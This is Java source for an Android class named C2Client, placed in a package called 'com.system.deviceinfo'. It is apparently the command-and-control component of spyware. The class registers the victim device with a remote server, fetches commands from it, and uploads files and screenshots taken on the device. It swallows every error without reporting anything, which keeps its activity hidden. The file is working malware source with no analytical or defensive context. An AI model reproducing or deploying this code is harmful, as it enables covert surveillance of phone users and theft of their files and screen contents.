package com.system.deviceinfo;

import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import org.json.JSONObject;
import java.io.*;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;

public class C2Client {

    public static JSONObject register(String c2Url, JSONObject deviceInfo) {
        try {
            return postJson(c2Url + "/register", deviceInfo);
        } catch (Exception e) {
            return new JSONObject();
        }
    }

    public static void postData(String url, JSONObject data) {
        try {
            postJson(url, data);
        } catch (Exception e) {}
    }

    public static JSONObject getCommand(String c2Url) {
        try {
            URL url = new URL(c2Url + "/commands");
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("GET");
            conn.setConnectTimeout(5000);
            conn.setReadTimeout(5000);

            int code = conn.getResponseCode();
            if (code == 200) {
                BufferedReader reader = new BufferedReader(new InputStreamReader(conn.getInputStream()));
                StringBuilder sb = new StringBuilder();
                String line;
                while ((line = reader.readLine()) != null) sb.append(line);
                reader.close();
                return new JSONObject(sb.toString());
            }
        } catch (Exception e) {}
        return null;
    }

    public static void uploadFile(String c2Url, String path, byte[] data) {
        try {
            URL url = new URL(c2Url + "/upload");
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            conn.setDoOutput(true);
            conn.setRequestProperty("Content-Type", "application/octet-stream");
            conn.setRequestProperty("X-File-Path", path);
            conn.setFixedLengthStreamingMode(data.length);

            OutputStream os = conn.getOutputStream();
            os.write(data);
            os.flush();
            os.close();
            conn.getResponseCode();
        } catch (Exception e) {}
    }

    public static void uploadScreenshot(String c2Url, Bitmap bitmap) {
        try {
            ByteArrayOutputStream baos = new ByteArrayOutputStream();
            bitmap.compress(Bitmap.CompressFormat.JPEG, 80, baos);
            uploadFile(c2Url, "screenshot_" + System.currentTimeMillis() + ".jpg", baos.toByteArray());
        } catch (Exception e) {}
    }

    private static JSONObject postJson(String urlStr, JSONObject json) throws Exception {
        URL url = new URL(urlStr);
        HttpURLConnection conn = (HttpURLConnection) url.openConnection();
        conn.setRequestMethod("POST");
        conn.setDoOutput(true);
        conn.setRequestProperty("Content-Type", "application/json");
        conn.setConnectTimeout(5000);
        conn.setReadTimeout(5000);

        byte[] data = json.toString().getBytes(StandardCharsets.UTF_8);
        conn.setFixedLengthStreamingMode(data.length);

        OutputStream os = conn.getOutputStream();
        os.write(data);
        os.flush();
        os.close();

        int code = conn.getResponseCode();
        if (code == 200) {
            BufferedReader reader = new BufferedReader(new InputStreamReader(conn.getInputStream()));
            StringBuilder sb = new StringBuilder();
            String line;
            while ((line = reader.readLine()) != null) sb.append(line);
            reader.close();
            return new JSONObject(sb.toString());
        }
        return new JSONObject();
    }
}
